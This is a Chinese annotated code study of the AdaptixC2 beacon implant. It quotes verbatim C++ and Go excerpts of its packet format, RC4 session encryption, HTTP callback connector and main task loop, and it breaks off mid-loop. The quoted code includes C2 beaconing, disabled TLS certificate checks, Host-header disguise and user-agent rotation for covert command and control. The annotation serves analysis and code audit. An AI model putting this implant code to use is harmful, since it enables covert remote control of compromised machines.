# Beacon 任务收发与主循环逐段注释（Packer / ConnectorHTTP / MainAgent / Go PackTasks 与 ProcessData）

本篇逐段对照 Beacon 上行/下行任务收发链路上的两端代码：C++ 侧的 `Packer.cpp`、`ConnectorHTTP.cpp`、`MainAgent.cpp`、`Connector.h`、`WaitMask.cpp`，以及 Go 侧插件的 `pl_main.go`（`Encrypt`/`Decrypt`/`PackTasks`/`CreateCommand` 尾部/`ProcessData`）、`pl_utils.go`（`RC4Crypt`、`decompressZlibData` 与时长/工作窗口解析）和服务端核心 `core/server/utils.go` 的会话加密封装。

阅读前先抓住两条主线：

1. **两个方向使用不同的整数与字节串字节序，各自成对闭合**：上行（Beacon→Server）由 C++ `Pack32`/`Pack16`/`PackBytes` 写**大端**，由 Go `Packer.ParseInt32`/`ParseBytes`（`binary.BigEndian`）读；下行（Server→Beacon）由 Go `PackArray`（`binary.LittleEndian`）写，由 C++ `Unpack32`（x86/x64 上 `memcpy` 本机小端）读。把两方向混在一起看，会误以为两端字节序写反了。
2. **RC4 分两层密钥**：心跳（`BuildBeat`）用静态 `encrypt_key` 加密并在监听器 `parseBeatAndData` 中解密；进入主循环后，`Exchange` 与 Go `PackData`/`ProcessData` 之间的往返 body 一律使用会话密钥 `SessionKey`（16 字节）加密，且两端对称调用同一个 `RC4Crypt`/`EncryptRC4`。

## 原文件与行范围

| 上游原文件（仓库相对路径） | 固定提交 | 本篇引用行范围 | 库内原文 |
| --- | --- | --- | --- |
| `AdaptixServer/extenders/beacon_agent/src_beacon/beacon/Packer.cpp` | `e99535c9ef4642190f7ea125c2983d1611f1a3f3` | 32-39、72-175、190-217 | [原文](../上游原文/AdaptixC2/AdaptixServer/extenders/beacon_agent/src_beacon/beacon/Packer.cpp) |
| `AdaptixServer/extenders/beacon_agent/src_beacon/beacon/ConnectorHTTP.cpp` | `e99535c9ef4642190f7ea125c2983d1611f1a3f3` | 91-133、183-240、249-311、312-396、398-414、416-457 | [原文](../上游原文/AdaptixC2/AdaptixServer/extenders/beacon_agent/src_beacon/beacon/ConnectorHTTP.cpp) |
| `AdaptixServer/extenders/beacon_agent/src_beacon/beacon/MainAgent.cpp` | `e99535c9ef4642190f7ea125c2983d1611f1a3f3` | 36-115 | [原文](../上游原文/AdaptixC2/AdaptixServer/extenders/beacon_agent/src_beacon/beacon/MainAgent.cpp) |
| `AdaptixServer/extenders/beacon_agent/src_beacon/beacon/Connector.h` | `e99535c9ef4642190f7ea125c2983d1611f1a3f3` | 5-31 | [原文](../上游原文/AdaptixC2/AdaptixServer/extenders/beacon_agent/src_beacon/beacon/Connector.h) |
| `AdaptixServer/extenders/beacon_agent/src_beacon/beacon/WaitMask.cpp` | `e99535c9ef4642190f7ea125c2983d1611f1a3f3` | 3-49 | [原文](../上游原文/AdaptixC2/AdaptixServer/extenders/beacon_agent/src_beacon/beacon/WaitMask.cpp) |
| `AdaptixServer/extenders/beacon_agent/pl_main.go` | `e99535c9ef4642190f7ea125c2983d1611f1a3f3` | 807-851、1489-1522、1524-1579、2468-2492 | [原文](../上游原文/AdaptixC2/AdaptixServer/extenders/beacon_agent/pl_main.go) |
| `AdaptixServer/extenders/beacon_agent/pl_utils.go` | `e99535c9ef4642190f7ea125c2983d1611f1a3f3` | 207-239、363-394 | [原文](../上游原文/AdaptixC2/AdaptixServer/extenders/beacon_agent/pl_utils.go) |
| `AdaptixServer/core/server/utils.go` | `e99535c9ef4642190f7ea125c2983d1611f1a3f3` | 107-123 | [原文](../上游原文/AdaptixC2/AdaptixServer/core/server/utils.go) |

> 说明：下方代码块为上游原文逐字节摘录（未改动换行、缩进与拼写）；「补写注释」为本库补写的中文解释，与原文分开排布。全部内容仅静态阅读，未编译、未加载、未运行。


## 1. C++ Packer：大端写入、本机小端读出与缓冲区游标

### Set32 原地回填大端长度（`AdaptixServer/extenders/beacon_agent/src_beacon/beacon/Packer.cpp` 第 32–39 行）

原文（[库内归档文件](../上游原文/AdaptixC2/AdaptixServer/extenders/beacon_agent/src_beacon/beacon/Packer.cpp)）：

```cpp
VOID Packer::Set32(ULONG index, ULONG value)
{
    PUCHAR place = this->buffer + index;
    place[0] = (value >> 24) & 0xFF;
    place[1] = (value >> 16) & 0xFF;
    place[2] = (value >> 8 ) & 0xFF;
    place[3] = (value      ) & 0xFF;
}
```

补写注释：

`Set32` 不改 `index` 和 `size`，只在指定偏移 `buffer + index` 写大端 32 位值（高字节在前），专门服务于 `MainAgent` 开头预留 4 字节占位、发送前用 `Set32(0, packerOut->datasize())` 回填总长的模式。注意回填的是整个缓冲区已写字节数（含这 4 字节头），对应 Go `ProcessData` 中 `size-4 == packer.Size()` 的校验。

### Pack32/Pack16/Pack8 大端写入（`AdaptixServer/extenders/beacon_agent/src_beacon/beacon/Packer.cpp` 第 72–106 行）

原文（[库内归档文件](../上游原文/AdaptixC2/AdaptixServer/extenders/beacon_agent/src_beacon/beacon/Packer.cpp)）：

```cpp
VOID Packer::Pack32(ULONG value)
{
    this->EnsureCapacity(sizeof(ULONG));

    PUCHAR place = this->buffer + this->index;
    place[0] = (value >> 24) & 0xFF;
    place[1] = (value >> 16) & 0xFF;
    place[2] = (value >> 8 ) & 0xFF;
    place[3] = (value      ) & 0xFF;

    this->size  += sizeof(ULONG);
    this->index += sizeof(ULONG);
}

VOID Packer::Pack16(WORD value)
{
    this->EnsureCapacity(sizeof(WORD));

    PUCHAR place = this->buffer + this->index;
    place[0] = (value >> 8) & 0xFF;
    place[1] = (value     ) & 0xFF;

    this->size  += sizeof(WORD);
    this->index += sizeof(WORD);
}

VOID Packer::Pack8(BYTE value)
{
    this->EnsureCapacity(sizeof(BYTE));

    (this->buffer + this->index)[0] = value;

    this->size  += 1;
    this->index += 1;
}
```

补写注释：

`Pack32`（72–84）按 `(value >> 24) ... (value)` 顺序写 4 个字节，是大端序。每次先调 `EnsureCapacity(4)`（按 `index + needed` 判断扩容），然后同时推进 `this->size` 与 `this->index`。在 `MainAgent` 中，`packerOut` 开头先写一个 `Pack32(0)` 占位，之后任务输出不断追加，发送前由 `Set32` 回填总长。

`Pack16`（86–96）同样是大端 2 字节，对应 Go 上行解析的 `ParseInt16`（大端 u16，用于 acp/oemcp/pid/tid 等 16 位字段）；`Pack8`（98–106）写单字节无字节序问题，并同步 `size` 与 `index`。

### PackBytes/PackStringA 带长度前缀与 PackFlatBytes 裸拼接（`AdaptixServer/extenders/beacon_agent/src_beacon/beacon/Packer.cpp` 第 108–134 行）

原文（[库内归档文件](../上游原文/AdaptixC2/AdaptixServer/extenders/beacon_agent/src_beacon/beacon/Packer.cpp)）：

```cpp
VOID Packer::PackBytes(PBYTE data, ULONG data_size)
{
    this->Pack32(data_size);

    if (data_size) {
        EnsureCapacity(data_size);
        memcpy(this->buffer + this->index, data, data_size);
        this->index += data_size;
        this->size = this->index;
    }
}

VOID Packer::PackStringA(LPSTR str)
{
    ULONG length = StrLenA(str); // +1;
    this->PackBytes( (BYTE*) str, length);
}

VOID Packer::PackFlatBytes(PBYTE data, ULONG data_size)
{
    if (data_size) {
        EnsureCapacity(data_size);
        memcpy(this->buffer + this->index, data, data_size);
        this->index += data_size;
        this->size = this->index;
    }
}
```

补写注释：

`PackBytes` 先 `Pack32(data_size)` 写大端 4 字节长度，再原样复制 `data`；`data_size == 0` 时只写长度 0。`PackStringA` 用 `StrLenA(str)`（源码 122 行注释掉了 `+1`），所以**字符串不带结尾 NUL**，就是 `[BE4 长度][字符字节]`，对应 Go 侧 `ParseBytes` 取切片与 `ParseString` 对结果做 `bytes.Trim(b, "\x00")` 的兼容处理。

`PackFlatBytes`（126–134）不写长度前缀，直接复制裸字节，用于调用方已经自行知道长度、只需连续拼接的场景（如文件块、隧道流等）。

### data()/datasize() 与 Clear(TRUE) 复用语义（`AdaptixServer/extenders/beacon_agent/src_beacon/beacon/Packer.cpp` 第 137–175 行）

原文（[库内归档文件](../上游原文/AdaptixC2/AdaptixServer/extenders/beacon_agent/src_beacon/beacon/Packer.cpp)）：

```cpp
PBYTE Packer::data()
{
    return this->buffer;
}

ULONG Packer::datasize()
{
    return this->index;
}

VOID Packer::Clear(BOOL renew)
{
    if (!renew) {
        if (this->buffer)
            MemFreeLocal((LPVOID*)&this->buffer, this->capacity);
        this->buffer   = NULL;
        this->capacity = 0;
        this->size     = 0;
        this->index    = 0;
        return;
    }
    else {
        if (this->buffer == NULL) {
            this->capacity = 4096;
            this->buffer = (BYTE*)MemAllocLocal(this->capacity);
        } 
        else if (this->capacity > 0x100000) { // 1MB
            MemFreeLocal((LPVOID*)&this->buffer, this->capacity);
            this->capacity = 4096;
            this->buffer = (BYTE*)MemAllocLocal(this->capacity);
        }
        else {
            memset(this->buffer, 0, this->capacity);
        }

        this->index = 0;
        this->size = 0;
    }
}
```

补写注释：

`data()` 返回 `this->buffer` 首地址，`datasize()` 返回的是 `this->index` 而非 `capacity`：在打包模式下 `index` 就是已写入字节数；在解包模式下 `index` 是**当前已消费偏移**（因此 `Commander::ProcessCommandTasks` 用 `inPacker->datasize() < packerSize + 4` 判断循环终止）。

`Clear(TRUE)` 重置 `index=0, size=0`：若原缓冲超过 `0x100000`（1 MiB）则释放并重新分配 4096 字节小缓冲，否则 `memset` 清零复用原缓冲——大批量传输后的大缓冲会被主动缩回，避免常驻内存膨胀。

### Unpack32/UnpackBytes：本机小端 memcpy 与无 NUL 切片（`AdaptixServer/extenders/beacon_agent/src_beacon/beacon/Packer.cpp` 第 190–217 行）

原文（[库内归档文件](../上游原文/AdaptixC2/AdaptixServer/extenders/beacon_agent/src_beacon/beacon/Packer.cpp)）：

```cpp
ULONG Packer::Unpack32()
{
    ULONG value = 0;
    if ( this->size - this->index < 4 )
        return 0;

    memcpy(&value, this->buffer + this->index, 4);

    this->index += 4;

    return value;
}

BYTE* Packer::UnpackBytes(ULONG* str_size)
{
    *str_size = this->Unpack32();

    if ( this->size - this->index < *str_size )
        return NULL;

    if (*str_size == 0)
        return NULL;

    BYTE* out = this->buffer + this->index;
    this->index += *str_size;

    return out;
}
```

补写注释：

`Unpack32`（190–201）用 `memcpy(&value, buffer + index, 4)` 把 4 字节拷进 `ULONG`——在 Windows x86/x64 小端机器上，这就是按**小端**解释整数，与 Go 下行 `PackArray` 的 `binary.LittleEndian` 完全对应。剩余字节不足 4 时返回 0 且**不推进 `index`**（调用方若依赖返回值判错需自行先验长度）。

`UnpackBytes`（203–217）先用 `Unpack32` 读小端长度，若剩余长度不足或长度为 0 返回 `NULL`（注意：长度为 0 返回 `NULL` 时游标已经推进了 4 字节长度本身）；否则返回指向 `this->buffer` 内部的**非拷贝指针**并推进 `index`，末尾不补 NUL，调用方必须配合 `str_size` 使用。`UnpackBytesCopy`（219 行起，未摘录）才是另分配内存并复制的版本。


## 2. ConnectorHTTP：请求头拼装、WinINet 会话与响应切片

### SetProfile：静态头拼接与心跳 Base64 内嵌（`AdaptixServer/extenders/beacon_agent/src_beacon/beacon/ConnectorHTTP.cpp` 第 91–133 行）

原文（[库内归档文件](../上游原文/AdaptixC2/AdaptixServer/extenders/beacon_agent/src_beacon/beacon/ConnectorHTTP.cpp)）：

```cpp
BOOL ConnectorHTTP::SetProfile(void* profilePtr, BYTE* beat, ULONG beatSize)
{
	ProfileHTTP profile = *(ProfileHTTP*)profilePtr;
	LPSTR encBeat = b64_encode(beat, beatSize);

	ULONG enc_beat_length = StrLenA(encBeat);
	ULONG param_length    = StrLenA((CHAR*)profile.parameter);
	ULONG headers_length  = StrLenA((CHAR*)profile.http_headers);

	CHAR* HttpHeaders = (CHAR*)this->functions->LocalAlloc(LPTR, param_length + enc_beat_length + headers_length + 5);
	memcpy(HttpHeaders, profile.http_headers, headers_length);
	ULONG index = headers_length;
	memcpy(HttpHeaders + index, profile.parameter, param_length);
	index += param_length;
	HttpHeaders[index++] = ':';
	HttpHeaders[index++] = ' ';
	memcpy(HttpHeaders + index, encBeat, enc_beat_length);
	index += enc_beat_length;
	HttpHeaders[index++] = '\r';
	HttpHeaders[index++] = '\n';
	HttpHeaders[index++] = 0;

	memset(encBeat, 0, enc_beat_length);
	this->functions->LocalFree(encBeat);
	encBeat = NULL;

	this->headers        = HttpHeaders;
	this->server_count   = profile.servers_count;
	this->server_address = (CHAR**)profile.servers;
	this->server_ports   = profile.ports;
	this->ssl            = profile.use_ssl;
	this->http_method    = (CHAR*)profile.http_method;
	this->uri_count      = profile.uri_count;
	this->uris           = (CHAR**) profile.uris;
	this->ua_count       = profile.ua_count;
	this->user_agents    = (CHAR**) profile.user_agents;
	this->hh_count       = profile.hh_count;
	this->host_headers   = (CHAR**) profile.host_headers;
	this->rotation_mode  = profile.rotation_mode;
	this->ans_size       = profile.ans_size;
	this->ans_pre_size   = profile.ans_pre_size;

	this->proxy_type     = profile.proxy_type;
```

补写注释：

`SetProfile` 把配置里的 `http_headers` 整理成自定义头字符串，并把心跳参数（`parameter`，默认 `X-Beacon-Id`）拼成 `<parameter>: <Base64心跳>
` 存进 `this->headers`（分配 `param_length + enc_beat_length + headers_length + 5` 字节）。因此**每一次 HTTP 请求都携带完整加密心跳**，服务端靠它在无状态 HTTP 上识别 Agent。代理地址、代理类型与账号密码等字段也在此段保存，供后续 `InternetOpenA` 与请求级代理认证选项使用。

### SendData 前半：每次调用强制重开句柄、SSL 忽略证书校验（`AdaptixServer/extenders/beacon_agent/src_beacon/beacon/ConnectorHTTP.cpp` 第 183–240 行）

原文（[库内归档文件](../上游原文/AdaptixC2/AdaptixServer/extenders/beacon_agent/src_beacon/beacon/ConnectorHTTP.cpp)）：

```cpp
void ConnectorHTTP::SendData(BYTE* data, ULONG data_size)
{
	this->recvSize = 0;
	this->recvData = 0;

	ULONG attempt = 0;
	BOOL  connected = FALSE;
	BOOL  result = FALSE;
	DWORD context = 0;

	// Close existing handles to force new UA per call
	if (this->hConnect) {
		this->functions->InternetCloseHandle(this->hConnect);
		this->hConnect = NULL;
	}
	if (this->hInternet) {
		this->functions->InternetCloseHandle(this->hInternet);
		this->hInternet = NULL;
	}

	while (!connected && attempt < this->server_count) {
		DWORD dwError = 0;

		if (!this->hInternet) {
			CHAR* currentUA = this->user_agents[this->ua_index];
			if (this->proxy_url != NULL) {
				this->hInternet = this->functions->InternetOpenA(currentUA, INTERNET_OPEN_TYPE_PROXY, this->proxy_url, NULL, 0);
			}
			else {
				this->hInternet = this->functions->InternetOpenA(currentUA, INTERNET_OPEN_TYPE_PRECONFIG, NULL, NULL, 0);
			}
		}
		if (this->hInternet) {

			if (!this->hConnect)
				this->hConnect = this->functions->InternetConnectA(this->hInternet, this->server_address[this->server_index], this->server_ports[this->server_index], NULL, NULL, INTERNET_SERVICE_HTTP, 0, (DWORD_PTR)&context);

			if (this->hConnect)
			{
				CHAR acceptTypes[] = { '*', '/', '*', 0 };
				LPCSTR rgpszAcceptTypes[] = { acceptTypes, 0 };
				DWORD flags = INTERNET_FLAG_RELOAD | INTERNET_FLAG_NO_CACHE_WRITE | INTERNET_FLAG_KEEP_CONNECTION | INTERNET_FLAG_NO_UI | INTERNET_FLAG_NO_COOKIES;
				if (this->ssl)
					flags |= INTERNET_FLAG_SECURE;

				CHAR* currentUri = this->uris[this->uri_index];
				HINTERNET hRequest = this->functions->HttpOpenRequestA(this->hConnect, this->http_method, currentUri, 0, 0, rgpszAcceptTypes, flags, (DWORD_PTR)&context);
				if (hRequest) {
					if (this->ssl) {
						DWORD dwFlags = 0;
						DWORD dwBuffer = sizeof(DWORD);
						result = this->functions->InternetQueryOptionA(hRequest, INTERNET_OPTION_SECURITY_FLAGS, &dwFlags, &dwBuffer);
						if (!result) {
							dwFlags = 0;
						}
						dwFlags |= SECURITY_FLAG_IGNORE_UNKNOWN_CA | SECURITY_FLAG_IGNORE_CERT_CN_INVALID | SECURITY_FLAG_IGNORE_CERT_DATE_INVALID | SECURITY_FLAG_IGNORE_REVOCATION | SECURITY_FLAG_IGNORE_WRONG_USAGE;
						this->functions->InternetSetOptionA(hRequest, INTERNET_OPTION_SECURITY_FLAGS, &dwFlags, sizeof(dwFlags));
					}
```

补写注释：

第 193–201 行注释写明 `Close existing handles to force new UA per call`：虽然请求标志里带了 `INTERNET_FLAG_KEEP_CONNECTION`（224 行），但每次 `SendData` 开头都会关闭 `hConnect` 与 `hInternet`，随后重新 `InternetOpenA`/`InternetConnectA`/`HttpOpenRequestA`。从网络侧看，**跨心跳通常不复用底层 TCP 长连接**，每次都是新的握手与请求；`Accept` 固定为 `*/*`，`flags` 含 `RELOAD | NO_CACHE_WRITE | NO_UI | NO_COOKIES`（226 行 ssl 时再加 `INTERNET_FLAG_SECURE`）。

SSL 分支（231–240）在 `INTERNET_OPTION_SECURITY_FLAGS` 上叠加 `SECURITY_FLAG_IGNORE_UNKNOWN_CA | IGNORE_CERT_CN_INVALID | IGNORE_CERT_DATE_INVALID | IGNORE_REVOCATION | IGNORE_WRONG_USAGE` 五位，使自签证书、CN 不匹配、过期或未过期的证书都能通过 WinINet 校验——这也解释了服务端自签证书没有 SAN 仍能通信的原因。

### HostHeader 手工拼装与 HttpSendRequestA（`AdaptixServer/extenders/beacon_agent/src_beacon/beacon/ConnectorHTTP.cpp` 第 249–311 行）

原文（[库内归档文件](../上游原文/AdaptixC2/AdaptixServer/extenders/beacon_agent/src_beacon/beacon/ConnectorHTTP.cpp)）：

```cpp
					// Build request headers with optional Host header
					CHAR* reqHeaders = this->headers;
					CHAR* tmpHeaders = NULL;
					if (this->hh_count > 0) {
						CHAR* currentHH = this->host_headers[this->hh_index];
						ULONG hhLen = StrLenA(currentHH);
						ULONG baseLen = StrLenA(this->headers);
						WORD currentPort = this->server_ports[this->server_index];

						BOOL hasPort = FALSE;
						for (ULONG i = 0; i < hhLen; i++) {
							if (currentHH[i] == ':') {
								hasPort = TRUE;
								break;
							}
						}

						BOOL needPort = FALSE;
						CHAR portStr[6] = {0};
						ULONG portLen = 0;
						if (!hasPort) {
							if ((this->ssl && currentPort != 443) || (!this->ssl && currentPort != 80)) {
								needPort = TRUE;
								WORD port = currentPort;
								if (port == 0) {
									portStr[portLen++] = '0';
								} else {
									CHAR temp[6];
									int tempIdx = 0;
									while (port > 0) {
										temp[tempIdx++] = '0' + (port % 10);
										port /= 10;
									}
									for (int i = tempIdx - 1; i >= 0; i--) {
										portStr[portLen++] = temp[i];
									}
								}
								portStr[portLen] = 0;
							}
						}

						ULONG allocSize = 6 + hhLen + (needPort ? 1 + portLen : 0) + 2 + baseLen + 1;
						tmpHeaders = (CHAR*)this->functions->LocalAlloc(LPTR, allocSize);
						ULONG off = 0;
						tmpHeaders[off++] = 'H'; tmpHeaders[off++] = 'o'; tmpHeaders[off++] = 's';
						tmpHeaders[off++] = 't'; tmpHeaders[off++] = ':'; tmpHeaders[off++] = ' ';
						memcpy(tmpHeaders + off, currentHH, hhLen); off += hhLen;
						if (needPort) {
							tmpHeaders[off++] = ':';
							memcpy(tmpHeaders + off, portStr, portLen); off += portLen;
						}
						tmpHeaders[off++] = '\r'; tmpHeaders[off++] = '\n';
						memcpy(tmpHeaders + off, this->headers, baseLen); off += baseLen;
						tmpHeaders[off] = 0;
						reqHeaders = tmpHeaders;
					}

					connected = this->functions->HttpSendRequestA(hRequest, reqHeaders, (DWORD)StrLenA(reqHeaders), (LPVOID)data, (DWORD)data_size);

					if (tmpHeaders) {
						memset(tmpHeaders, 0, StrLenA(tmpHeaders));
						this->functions->LocalFree(tmpHeaders);
					}
```

补写注释：

配置了 `host_headers`（Domain Fronting/Host 伪装）时，客户端手拼一行 `Host: <hh>[:port]
` 再接在 `this->headers` 前面：若 `currentHH` 里已含 `:` 视为自带端口；否则当 HTTPS 非 443 或 HTTP 非 80 时补上 `:port`（`needPort` 计算在 266–288 行，注意这是**手写十进制倒序再翻转**，`port == 0` 特判为 `'0'`）。`tmpHeaders` 用完立即 `memset` 清零再 `LocalFree`（308–310）。最后 `HttpSendRequestA` 把 `data`（已用 `SessionKey` 加密的密文，或空包心跳时的 NULL/0）作为请求体发出。

### SendData 响应读取：只认 200、Content-Length 循环边界与 chunked 分支（`AdaptixServer/extenders/beacon_agent/src_beacon/beacon/ConnectorHTTP.cpp` 第 312–396 行）

原文（[库内归档文件](../上游原文/AdaptixC2/AdaptixServer/extenders/beacon_agent/src_beacon/beacon/ConnectorHTTP.cpp)）：

```cpp
					if (connected) {
						char statusCode[255];
						DWORD statusCodeLenght = 255;
						BOOL result = this->functions->HttpQueryInfoA(hRequest, HTTP_QUERY_STATUS_CODE, statusCode, &statusCodeLenght, 0);

						if (result && _atoi(statusCode) == 200) {
							DWORD answerSize = 0;
							DWORD dwLengthDataSize = sizeof(DWORD);
							result = this->functions->HttpQueryInfoA(hRequest, HTTP_QUERY_CONTENT_LENGTH | HTTP_QUERY_FLAG_NUMBER, &answerSize, &dwLengthDataSize, NULL);

							if (result) {
								DWORD dwNumberOfBytesAvailable = 0;
								result = this->functions->InternetQueryDataAvailable(hRequest, &dwNumberOfBytesAvailable, 0, 0);

								if (result && answerSize > 0) {
									ULONG numberReadedBytes = 0;
									DWORD readedBytes = 0;
									BYTE* buffer = (BYTE*)this->functions->LocalAlloc(LPTR, answerSize);

									while (numberReadedBytes < answerSize) {
										result = this->functions->InternetReadFile(hRequest, buffer + numberReadedBytes, dwNumberOfBytesAvailable, &readedBytes);
										if (!result || !readedBytes) {
											break;
										}
										numberReadedBytes += readedBytes;
									}
									this->recvSize = numberReadedBytes;
									this->recvData = buffer;
								}
							}
							else if (this->functions->GetLastError() == ERROR_HTTP_HEADER_NOT_FOUND) {
								ULONG numberReadedBytes = 0;
								DWORD readedBytes = 0;
								BYTE* buffer = (BYTE*)this->functions->LocalAlloc(LPTR, 0);
								DWORD dwNumberOfBytesAvailable = 0;

								while (1) {
									result = this->functions->InternetQueryDataAvailable(hRequest, &dwNumberOfBytesAvailable, 0, 0);
									if (!result || !dwNumberOfBytesAvailable)
										break;

									buffer = (BYTE*)this->functions->LocalReAlloc(buffer, dwNumberOfBytesAvailable + numberReadedBytes, LMEM_MOVEABLE);
									result = this->functions->InternetReadFile(hRequest, buffer + numberReadedBytes, dwNumberOfBytesAvailable, &readedBytes);
									if (!result || !readedBytes) {
										break;
									}
									numberReadedBytes += readedBytes;
								}

								if (numberReadedBytes) {
									this->recvSize = numberReadedBytes;
									this->recvData = buffer;
								}
								else {
									this->functions->LocalFree(buffer);
								}
							}
						}
					}
					else {
						dwError = this->functions->GetLastError();
					}
					this->functions->InternetCloseHandle(hRequest);
				}
			}

			attempt++;
			if (!connected) {
				if (this->hConnect) {
					this->functions->InternetCloseHandle(this->hConnect);
					this->hConnect = NULL;
				}
				if (this->hInternet) {
					this->functions->InternetCloseHandle(this->hInternet);
					this->hInternet = NULL;
				}

				this->functions->InternetSetOptionA(NULL, INTERNET_OPTION_SETTINGS_CHANGED, NULL, 0);
				this->functions->InternetSetOptionA(NULL, INTERNET_OPTION_REFRESH, NULL, 0);

				this->server_index = (this->server_index + 1) % this->server_count;
			}

		}
	}
```

补写注释：

HTTP 状态码必须精确等于 `200`（317 行 `_atoi(statusCode) == 200`）；404 或代理改写出的其它状态码一律视为失败并进入重试/故障切换。响应体有两条读取路径：

- 有 `Content-Length`（320–340 行）：按声明的 `answerSize` `LocalAlloc` 一块缓冲，然后循环 `InternetReadFile`。**静态阅读可指出一处边界隐患**：第 332 行每次读取请求的长度都是循环前只查询了一次的 `dwNumberOfBytesAvailable`，没有在循环内重新查询，也没有按 `answerSize - numberReadedBytes` 收缩；正常 WinINet 分块返回通常不超过请求长度，但若对端发来越界流且 WinINet 单次返回超过剩余容量，理论上存在越界写入风险（未动态验证，仅作代码审计记录）。读取循环 `break` 后不论是否读满都把 `numberReadedBytes` 赋给 `this->recvSize`。
- 无 `Content-Length` 且 `GetLastError() == ERROR_HTTP_HEADER_NOT_FOUND`（342–368 行）：循环 `InternetQueryDataAvailable` + `LocalReAlloc` 追加，直到可用字节为 0 或读取失败。由于监听器返回的是 `ctx.Writer.Write(html)` 的短响应，正常响应通常带 `Content-Length`。

还要区分“发送失败”与“状态码非 200”：细读第 306 行与第 378–393 行可知，`connected` 接收的是 `HttpSendRequestA` 的布尔返回值，`while (!connected && attempt < server_count)` 与 `if (!connected)` 分支只在 **HTTP 传输层发送失败**时才生效（关闭 `hConnect`/`hInternet`、调 `InternetSetOptionA` 刷新设置并 `server_index = (server_index + 1) % server_count`）。若请求成功发出、但对端返回 404 或 500（例如 URI 配错或中间设备拦截改写状态码），`connected` 已经为 TRUE，`while` 条件立即终止——单次 `SendData` 内**不会重试也不会触发服务器故障切换**，只会在循环末尾按 `rotation_mode` 做一次常规索引轮换。

### 索引轮换：rotation_mode 随机或轮询（`AdaptixServer/extenders/beacon_agent/src_beacon/beacon/ConnectorHTTP.cpp` 第 398–414 行）

原文（[库内归档文件](../上游原文/AdaptixC2/AdaptixServer/extenders/beacon_agent/src_beacon/beacon/ConnectorHTTP.cpp)）：

```cpp
	// Rotate indices for next callback (active round-robin) — once per call,
	// after the retry loop, so the failover increment above is not undone.
	if (this->rotation_mode == 1) {
		this->uri_index = GenerateRandom32() % this->uri_count;
		this->ua_index = GenerateRandom32() % this->ua_count;
		this->server_index = GenerateRandom32() % this->server_count;
		if (this->hh_count > 0)
			this->hh_index = GenerateRandom32() % this->hh_count;
	}
	else {
		this->uri_index = (this->uri_index + 1) % this->uri_count;
		this->ua_index = (this->ua_index + 1) % this->ua_count;
		this->server_index = (this->server_index + 1) % this->server_count;
		if (this->hh_count > 0)
			this->hh_index = (this->hh_index + 1) % this->hh_count;
	}
}
```

补写注释：

重试循环结束后统一轮换 `uri_index`、`ua_index`、`server_index`，有 `host_headers` 时也轮换 `hh_index`。`rotation_mode == 1` 为独立随机取模，否则为 +1 取模轮询。注意 `ua_index` 的轮换在下次调用才生效，因为每次 `SendData` 开头都会关闭 `hInternet` 并在 `InternetOpenA` 时用 `this->user_agents[this->ua_index]` 新建——关闭重开句柄正是为了让新 UA 真正生效。

### RecvData/RecvSize/RecvClear/Exchange：页面偏移切片与 SessionKey 原地加解密（`AdaptixServer/extenders/beacon_agent/src_beacon/beacon/ConnectorHTTP.cpp` 第 416–457 行）

原文（[库内归档文件](../上游原文/AdaptixC2/AdaptixServer/extenders/beacon_agent/src_beacon/beacon/ConnectorHTTP.cpp)）：

```cpp
BYTE* ConnectorHTTP::RecvData()
{
	if (this->recvData)
		return this->recvData + this->ans_pre_size;
	else
		return NULL;
}

int ConnectorHTTP::RecvSize()
{
	if (this->recvSize < this->ans_size)
		return 0;

	return this->recvSize - this->ans_size;
}

void ConnectorHTTP::RecvClear()
{
	if (this->recvData && this->recvSize) {
		memset(this->recvData, 0, this->recvSize);
		this->functions->LocalFree(this->recvData);
		this->recvData = NULL;
	}
}

void ConnectorHTTP::Exchange(BYTE* plainData, ULONG plainSize, BYTE* sessionKey)
{
	if (plainData && plainSize > 0) {
		EncryptRC4(plainData, plainSize, sessionKey, 16);
		this->SendData(plainData, plainSize);
	}
	else {
		this->SendData(NULL, 0);
	}

	if (this->recvSize > 0 && this->recvData) {
		int dataSize = this->RecvSize();
		BYTE* dataPtr = this->RecvData();
		if (dataSize > 0 && dataPtr)
			DecryptRC4(dataPtr, dataSize, sessionKey, 16);
	}
}
```

补写注释：

`RecvData()` 返回 `this->recvData + this->ans_pre_size`（跳过响应模板前缀）；`RecvSize()` 在 `recvSize >= ans_size` 时返回 `recvSize - ans_size`（`ans_size = ansOffset2 + ans_pre_size`，即后缀长度+前缀长度，所以减去后正好剩下模板中间密文段的长度），不足则返回 0。因此客户端**不需要做 Base64 解码或 JSON 解析**，只要在固定偏移切一刀即可拿到 RC4 密文；这也要求服务端返回的模板前后的内容长度必须与 `GenerateProfiles` 里写死的 `ansOffset1/ansOffset2` 严格一致（对应 `Edit` 修改 `WebPageOutput` 后旧载荷偏移失效的风险）。

`Exchange`（441–457）先对待发明文原地 `EncryptRC4(..., sessionKey, 16)` 再 `SendData`；收到响应切片后在原缓冲上 `DecryptRC4`（RC4 加解密同函数，`Crypt.cpp` 对称）。若本次是 `Exchange(nullptr, 0, ...)` 空心跳，则请求体为空（纯靠 `X-Beacon-Id` 头携带心跳），返回若有任务照样切偏移解密。


## 3. 主循环、hasOutput 跳睡、工作窗口与退出

### AgentMain：双层 do-while 与上行打包主循环（`AdaptixServer/extenders/beacon_agent/src_beacon/beacon/MainAgent.cpp` 第 36–115 行）

原文（[库内归档文件](../上游原文/AdaptixC2/AdaptixServer/extenders/beacon_agent/src_beacon/beacon/MainAgent.cpp)）：

```cpp
DWORD WINAPI AgentMain(LPVOID lpParam)
{
	if (!ApiLoad())
		return 0;

	g_Agent = new Agent();
	g_Connector = CreateConnector();

	g_AsyncBofManager = new Boffer();
	g_AsyncBofManager->Initialize();

	ULONG beatSize = 0;
	BYTE* beat = g_Agent->BuildBeat(&beatSize);

	if (!g_Connector->SetProfile(&g_Agent->config->profile, beat, beatSize))
		return 0;

	MemFreeLocal((LPVOID*)&beat, beatSize);

	Packer* packerOut = new Packer();
	packerOut->Pack32(0);

	do {
		if (!g_Connector->WaitForConnection())
			continue;

		do {
			if (packerOut->datasize() > 4) {
				packerOut->Set32(0, packerOut->datasize());
				g_Connector->Exchange(packerOut->data(), packerOut->datasize(), g_Agent->SessionKey);
				packerOut->Clear(TRUE);
				packerOut->Pack32(0);
			}
			else {
				g_Connector->Exchange(nullptr, 0, g_Agent->SessionKey);
			}

			if (g_Connector->RecvSize() > 0 && g_Connector->RecvData())
				g_Agent->commander->ProcessCommandTasks(g_Connector->RecvData(), g_Connector->RecvSize(), packerOut);
			g_Connector->RecvClear();

			g_Agent->downloader->ProcessDownloader(packerOut);
			g_Agent->jober->ProcessJobs(packerOut);
